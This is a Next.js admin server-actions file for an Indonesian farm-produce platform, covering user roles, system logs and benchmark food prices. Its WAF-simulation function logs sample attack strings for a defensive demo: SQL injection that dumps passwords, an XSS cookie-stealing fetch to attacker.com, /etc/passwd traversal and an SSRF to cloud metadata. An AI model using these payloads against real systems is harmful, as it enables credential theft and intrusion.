"use server";

import { prisma } from "@/lib/prisma";
import { getServerSession } from "next-auth";
import { authOptions } from "@/app/api/auth/[...nextauth]/route";
import { revalidatePath } from "next/cache";
import { Role, LogType, LogSeverity, Prisma } from "@prisma/client";
import {
  logServerEvent,
  logWafEvent,
  getServerSystemMetrics,
} from "@/lib/system-logger";
import { cleanupExpiredImages } from "@/lib/cleanup";
import { STANDARD_BENCHMARKS } from "@/lib/benchmark-presets";

async function verifyAdminSession() {
  const session = await getServerSession(authOptions);
  if (!session?.user?.id || session.user.role !== "ADMIN") {
    throw new Error("Akses ditolak: Hanya Administrator yang diizinkan.");
  }

  // Verifikasi ulang role langsung ke DB agar pencabutan role/penghapusan akun berlaku instan (tidak menunggu JWT expire)
  const dbUser = await prisma.user.findUnique({
    where: { id: session.user.id },
    select: { id: true, role: true },
  });
  if (!dbUser || dbUser.role !== "ADMIN") {
    throw new Error("Akses ditolak: Hak akses Administrator sudah tidak berlaku.");
  }

  return session;
}

export async function changeUserRoleAction(userId: string, newRole: Role) {
  try {
    const session = await verifyAdminSession();

    if (userId === session.user.id) {
      return { success: false, message: "Tidak dapat mengubah role akun admin sendiri." };
    }

    const targetUser = await prisma.user.findUnique({
      where: { id: userId },
      select: { username: true, role: true },
    });

    await prisma.user.update({
      where: { id: userId },
      data: { role: newRole },
    });

    await logServerEvent({
      severity: "WARN",
      action: "ADMIN_ROLE_CHANGE",
      message: `Admin '${session.user.username}' mengubah role user '${targetUser?.username}' dari ${targetUser?.role} ke ${newRole}`,
      endpoint: "ServerAction:changeUserRoleAction",
      userId: session.user.id,
      metadata: {
        targetUserId: userId,
        targetUsername: targetUser?.username,
        oldRole: targetUser?.role,
        newRole,
      },
    });

    revalidatePath("/admin");
    return { success: true, message: `Role pengguna berhasil diubah ke ${newRole}!` };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Terjadi kesalahan saat mengubah role.";
    return { success: false, message: msg };
  }
}

export async function deleteUserAction(userId: string) {
  try {
    const session = await verifyAdminSession();

    if (userId === session.user.id) {
      return { success: false, message: "Tidak dapat menghapus akun admin sendiri." };
    }

    const targetUser = await prisma.user.findUnique({
      where: { id: userId },
      select: { username: true, role: true },
    });

    await prisma.user.delete({
      where: { id: userId },
    });

    await logServerEvent({
      severity: "CRITICAL",
      action: "ADMIN_DELETE_USER",
      message: `Admin '${session.user.username}' menghapus permanen akun user '${targetUser?.username}' (Role: ${targetUser?.role})`,
      endpoint: "ServerAction:deleteUserAction",
      userId: session.user.id,
      metadata: {
        deletedUserId: userId,
        deletedUsername: targetUser?.username,
        deletedRole: targetUser?.role,
      },
    });

    revalidatePath("/admin");
    return { success: true, message: "Akun pengguna berhasil dihapus dari platform." };
  } catch (error: unknown) {
    console.error("Gagal menghapus user:", error);
    return { success: false, message: "Gagal menghapus akun (mungkin terkait relasi pesanan aktif)." };
  }
}

export interface GetLogsParams {
  type?: LogType | "ALL";
  severity?: LogSeverity | "ALL";
  action?: string;
  search?: string;
  page?: number;
  limit?: number;
}

export async function getLogsAction(params: GetLogsParams = {}) {
  try {
    await verifyAdminSession();

    const {
      type = "ALL",
      severity = "ALL",
      action,
      search,
      page = 1,
      limit: rawLimit = 25,
    } = params;

    const safePage = Math.max(1, Math.floor(Number(page) || 1));
    const limit = Math.min(Math.max(1, Math.floor(Number(rawLimit) || 25)), 100);

    const where: Prisma.SystemLogWhereInput = {};

    if (type !== "ALL") {
      where.type = type;
    }

    if (severity !== "ALL") {
      where.severity = severity;
    }

    if (action && action.trim() !== "") {
      where.action = { contains: action.trim().slice(0, 80), mode: "insensitive" };
    }

    if (search && search.trim() !== "") {
      const q = search.trim().slice(0, 100);
      where.OR = [
        { message: { contains: q, mode: "insensitive" } },
        { action: { contains: q, mode: "insensitive" } },
        { ipAddress: { contains: q, mode: "insensitive" } },
        { endpoint: { contains: q, mode: "insensitive" } },
      ];
    }

    const skip = (safePage - 1) * limit;

    const [total, logs] = await Promise.all([
      prisma.systemLog.count({ where }),
      prisma.systemLog.findMany({
        where,
        orderBy: { createdAt: "desc" },
        skip,
        take: limit,
      }),
    ]);

    return {
      success: true,
      logs: logs.map((l) => ({
        ...l,
        createdAt: l.createdAt.toISOString(),
      })),
      total,
      page: safePage,
      totalPages: Math.ceil(total / limit),
    };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Gagal mengambil log sistem.";
    return { success: false, error: msg, logs: [], total: 0, page: 1, totalPages: 0 };
  }
}

export async function getServerMetricsAction() {
  try {
    await verifyAdminSession();
    const metrics = await getServerSystemMetrics();
    return { success: true, metrics };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Gagal mengambil metrik server.";
    return { success: false, error: msg };
  }
}

export async function clearOldLogsAction(daysToKeep = 7) {
  try {
    const session = await verifyAdminSession();

    const cutoffDate = new Date(Date.now() - daysToKeep * 24 * 60 * 60 * 1000);

    const deleted = await prisma.systemLog.deleteMany({
      where: {
        createdAt: { lt: cutoffDate },
      },
    });

    await logServerEvent({
      severity: "INFO",
      action: "ADMIN_CLEAR_LOGS",
      message: `Admin '${session.user.username}' membersihkan ${deleted.count} log sistem yang lebih lama dari ${daysToKeep} hari.`,
      userId: session.user.id,
      metadata: { deletedCount: deleted.count, daysToKeep },
    });

    revalidatePath("/admin");
    return {
      success: true,
      message: `Berhasil membersihkan ${deleted.count} log yang berumur lebih dari ${daysToKeep} hari.`,
      deletedCount: deleted.count,
    };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Gagal membersihkan log.";
    return { success: false, message: msg };
  }
}

export async function triggerManualCronCleanupAction() {
  try {
    const session = await verifyAdminSession();

    const result = await cleanupExpiredImages(100);

    await logServerEvent({
      severity: "INFO",
      action: "MANUAL_CRON_CLEANUP",
      message: `Admin '${session.user.username}' memicu pembersihan foto kadaluarsa secara manual.`,
      userId: session.user.id,
      metadata: { ...result },
    });

    revalidatePath("/admin");
    return {
      success: true,
      message: `Pembersihan berhasil! Dihapus: ${result.deletedProducts} produk, Diarsipkan: ${result.archivedProducts} produk, Foto pesanan: ${result.cleanedOrders}.`,
      result,
    };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Gagal menjalankan pembersihan.";
    return { success: false, message: msg };
  }
}

export async function simulateWafAttackAction(attackType: string) {
  try {
    const session = await verifyAdminSession();

    let action = "WAF_SIMULATED_ATTACK";
    let severity: LogSeverity = "ALERT";
    let message = "Simulasi pengujian deteksi WAF";
    let endpoint = "/api/v1/search";
    let metadata: Record<string, unknown> = { attackType, simulatedBy: session.user.username };

    switch (attackType) {
      case "SQLI":
        action = "SQL_INJECTION_DETECTED";
        severity = "CRITICAL";
        endpoint = "/api/products?search=' UNION SELECT username, password FROM users --";
        message = "Injeksi SQL terdeteksi dalam kueri parameter URL: Pola 'UNION SELECT' diblokir oleh WAF.";
        metadata = { payload: "' UNION SELECT username, password FROM users --", threat: "CWE-89: SQL Injection" };
        break;

      case "XSS":
        action = "XSS_ATTACK_DETECTED";
        severity = "ALERT";
        endpoint = "/restoran/katalog?query=<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>";
        message = "Cross-Site Scripting (XSS) payload terdeteksi dalam parameter pencarian dan dinetralkan oleh WAF.";
        metadata = { payload: "<script>alert(document.cookie)</script>", threat: "CWE-79: Reflected XSS" };
        break;

      case "PATH_TRAVERSAL":
        action = "PATH_TRAVERSAL_ATTACK";
        severity = "CRITICAL";
        endpoint = "/public/uploads/../../../../etc/passwd";
        message = "Percobaan Path Traversal (Directory Traversal) diblokir: Percobaan pembacaan berkas sistem root.";
        metadata = { targetFile: "/etc/passwd", pathPattern: "../", threat: "CWE-22: Path Traversal" };
        break;

      case "RATE_LIMIT":
        action = "RATE_LIMIT_EXCEEDED";
        severity = "WARN";
        endpoint = "ServerAction:placeOrderAction";
        message = "Batas laju kueri terlampaui (15 request / 10 detik). IP pengirim ditahan sementara (HTTP 429 Too Many Requests).";
        metadata = { limit: 10, currentHits: 16, retryAfterSeconds: 60, threat: "OWASP A04: DoS / Brute Force Flooding" };
        break;

      case "MAGIC_BYTES":
        action = "MAGIC_BYTES_REJECTED";
        severity = "ALERT";
        endpoint = "ServerAction:uploadHarvestImage";
        message = "Berkas 'exploit.php.jpg' ditolak: Ekstensi manipulatif JPG namun header biner asli bukan JPEG/PNG/WEBP (MIME Spoofing).";
        metadata = { fileName: "exploit.php.jpg", headerHex: "3C 3F 70 68 70", threat: "OWASP A08: Malicious File Upload" };
        break;

      case "SSRF":
        action = "SSRF_ATTEMPT_BLOCKED";
        severity = "CRITICAL";
        endpoint = "/api/fetch-webhook?target=http://169.254.169.254/latest/meta-data/";
        message = "Percobaan SSRF ke Cloud Metadata AWS/GCP (169.254.169.254) diblokir secara otomatis oleh SSRF Guard.";
        metadata = { targetUrl: "http://169.254.169.254/latest/meta-data/", threat: "CWE-918: Server-Side Request Forgery" };
        break;

      case "UNAUTHORIZED_ADMIN":
        action = "UNAUTHORIZED_ADMIN_ACCESS";
        severity = "ALERT";
        endpoint = "/admin";
        message = "Percobaan akses tidak terotorisasi ke modul Administrator dari user anonim.";
        metadata = { url: "/admin", threat: "OWASP A01: Broken Access Control (Auto-Ban Eligible)" };
        break;

      default:
        action = "WAF_PROBE_BLOCKED";
        severity = "WARN";
        message = "Pengujian keamanan WAF umum berhasil dicatat.";
    }

    const newLog = await logWafEvent({
      severity,
      action,
      message,
      endpoint,
      method: "POST",
      ipAddress: "203.0.113.195 (Simulated Attacker IP)",
      userAgent: "Mozilla/5.0 (Kali Linux; SecurityAuditScanner/1.0)",
      userId: session.user.id,
      metadata,
    });

    revalidatePath("/admin");
    return {
      success: true,
      message: `Simulasi serangan '${attackType}' berhasil dipicu dan dicatat oleh WAF!`,
      log: newLog ? { ...newLog, createdAt: newLog.createdAt.toISOString() } : null,
    };
  } catch (error: unknown) {
    const msg = error instanceof Error ? error.message : "Gagal memicu simulasi.";
    return { success: false, message: msg };
  }
}

// ==========================================
// PENGELOLAAN HARGA ACUAN PANGAN PEMERINTAH (BPS / BAPANAS / KEMENDAG)
// ==========================================

export interface BenchmarkPriceInput {
  commodityName: string;
  category: string;
  unit: string;
  priceFarmer: number;
  priceConsumer: number;
  source: string;
  region?: string;
  notes?: string;
}

export async function createBenchmarkPriceAction(data: BenchmarkPriceInput) {
  try {
    const session = await verifyAdminSession();

    const commodityName = (data.commodityName || "").trim().slice(0, 100);
    const category = (data.category || "SAYURAN").trim().toUpperCase();
    const unit = (data.unit || "kg").trim().slice(0, 20);
    const priceFarmer = Math.floor(Number(data.priceFarmer));
    const priceConsumer = Math.floor(Number(data.priceConsumer));
    const source = (data.source || "BPS").trim().toUpperCase();
    const region = (data.region || "Nasional").trim().slice(0, 50);
    const notes = (data.notes || "").trim().slice(0, 250);

    if (!commodityName || isNaN(priceFarmer) || isNaN(priceConsumer) || priceFarmer <= 0 || priceConsumer <= 0) {
      return { success: false, message: "Nama komoditas, harga acuan petani, dan harga konsumen harus diisi dengan angka positif yang valid." };
    }

    if (priceConsumer < priceFarmer) {
      return { success: false, message: "Harga acuan konsumen/eceran tidak boleh lebih rendah dari harga acuan tingkat petani." };
    }

    const created = await prisma.benchmarkPrice.create({
      data: {
        commodityName,
        category,
        unit,
        priceFarmer,
        priceConsumer,
        source,
        region,
        notes: notes || null,
        createdById: session.user.id,
      },
    });

    await logServerEvent({
      severity: "INFO",
      action: "ADMIN_CREATE_BENCHMARK",
      message: `Admin '${session.user.username}' menambahkan harga acuan '${commodityName}' (Petani: Rp ${priceFarmer.toLocaleString("id-ID")}, Konsumen: Rp ${priceConsumer.toLocaleString("id-ID")}) sumber ${source}`,
      endpoint: "ServerAction:createBenchmarkPriceAction",
      userId: session.user.id,
      metadata: { benchmarkId: created.id, commodityName, priceFarmer, priceConsumer, source },
    });

    revalidatePath("/admin");
    revalidatePath("/petani");
    revalidatePath("/hub");
    revalidatePath("/restoran");

    return { success: true, message: `Harga acuan pemerintah untuk "${commodityName}" berhasil disimpan!` };
  } catch (error: unknown) {
    console.error("Gagal menambah harga acuan:", error);
    return { success: false, message: "Terjadi kesalahan saat menyimpan harga acuan." };
  }
}

export async function updateBenchmarkPriceAction(id: string, data: BenchmarkPriceInput) {
  try {
    const session = await verifyAdminSession();

    const commodityName = (data.commodityName || "").trim().slice(0, 100);
    const category = (data.category || "SAYURAN").trim().toUpperCase();
    const unit = (data.unit || "kg").trim().slice(0, 20);
    const priceFarmer = Math.floor(Number(data.priceFarmer));
    const priceConsumer = Math.floor(Number(data.priceConsumer));
    const source = (data.source || "BPS").trim().toUpperCase();
    const region = (data.region || "Nasional").trim().slice(0, 50);
    const notes = (data.notes || "").trim().slice(0, 250);

    if (!id || !commodityName || isNaN(priceFarmer) || isNaN(priceConsumer) || priceFarmer <= 0 || priceConsumer <= 0) {
      return { success: false, message: "Data tidak valid atau belum lengkap." };
    }

    if (priceConsumer < priceFarmer) {
      return { success: false, message: "Harga acuan konsumen/eceran tidak boleh lebih rendah dari harga acuan petani." };
    }

    await prisma.benchmarkPrice.update({
      where: { id },
      data: {
        commodityName,
        category,
        unit,
        priceFarmer,
        priceConsumer,
        source,
        region,
        notes: notes || null,
        createdById: session.user.id,
      },
    });

    await logServerEvent({
      severity: "INFO",
      action: "ADMIN_UPDATE_BENCHMARK",
      message: `Admin '${session.user.username}' memperbarui harga acuan '${commodityName}' (Petani: Rp ${priceFarmer.toLocaleString("id-ID")}, Konsumen: Rp ${priceConsumer.toLocaleString("id-ID")})`,
      endpoint: "ServerAction:updateBenchmarkPriceAction",
      userId: session.user.id,
      metadata: { benchmarkId: id, commodityName, priceFarmer, priceConsumer, source },
    });

    revalidatePath("/admin");
    revalidatePath("/petani");
    revalidatePath("/hub");
    revalidatePath("/restoran");

    return { success: true, message: `Harga acuan "${commodityName}" berhasil diperbarui!` };
  } catch (error: unknown) {
    console.error("Gagal mengubah harga acuan:", error);
    return { success: false, message: "Gagal memperbarui harga acuan." };
  }
}

export async function deleteBenchmarkPriceAction(id: string) {
  try {
    const session = await verifyAdminSession();

    const existing = await prisma.benchmarkPrice.findUnique({
      where: { id },
    });

    if (!existing) {
      return { success: false, message: "Data harga acuan tidak ditemukan." };
    }

    await prisma.benchmarkPrice.delete({
      where: { id },
    });

    await logServerEvent({
      severity: "WARN",
      action: "ADMIN_DELETE_BENCHMARK",
      message: `Admin '${session.user.username}' menghapus harga acuan '${existing.commodityName}'`,
      endpoint: "ServerAction:deleteBenchmarkPriceAction",
      userId: session.user.id,
      metadata: { benchmarkId: id, commodityName: existing.commodityName },
    });

    revalidatePath("/admin");
    revalidatePath("/petani");
    revalidatePath("/hub");
    revalidatePath("/restoran");

    return { success: true, message: `Harga acuan "${existing.commodityName}" berhasil dihapus!` };
  } catch (error: unknown) {
    console.error("Gagal menghapus harga acuan:", error);
    return { success: false, message: "Terjadi kesalahan saat menghapus harga acuan." };
  }
}

export async function seedStandardBenchmarkPricesAction() {
  try {
    const session = await verifyAdminSession();

    const benchmarkNames = STANDARD_BENCHMARKS.map((item) => item.commodityName);
    const existingRows = await prisma.benchmarkPrice.findMany({
      where: { commodityName: { in: benchmarkNames } },
      select: { commodityName: true },
    });
    const existingNames = new Set(existingRows.map((r) => r.commodityName));

    const toInsert = STANDARD_BENCHMARKS.filter(
      (item) => !existingNames.has(item.commodityName)
    ).map((item) => ({
      commodityName: item.commodityName,
      category: item.category,
      unit: item.unit,
      priceFarmer: item.priceFarmer,
      priceConsumer: item.priceConsumer,
      source: item.source,
      region: item.region,
      notes: item.notes,
      createdById: session.user.id,
    }));

    let insertedCount = 0;
    if (toInsert.length > 0) {
      const created = await prisma.benchmarkPrice.createMany({
        data: toInsert,
      });
      insertedCount = created.count;
    }

    await logServerEvent({
      severity: "INFO",
      action: "ADMIN_SEED_BENCHMARK",
      message: `Admin '${session.user.username}' memuat ${insertedCount} data acuan harga pangan BPS & Bapanas standar`,
      endpoint: "ServerAction:seedStandardBenchmarkPricesAction",
      userId: session.user.id,
      metadata: { insertedCount },
    });

    revalidatePath("/admin");
    revalidatePath("/petani");
    revalidatePath("/hub");
    revalidatePath("/restoran");

    return {
      success: true,
      message: `${insertedCount} komoditas harga acuan BPS/Bapanas berhasil dimuat ke sistem!`,
    };
  } catch (error: unknown) {
    console.error("Gagal memuat preset acuan:", error);
    return { success: false, message: "Terjadi kesalahan saat memuat acuan standar." };
  }
}
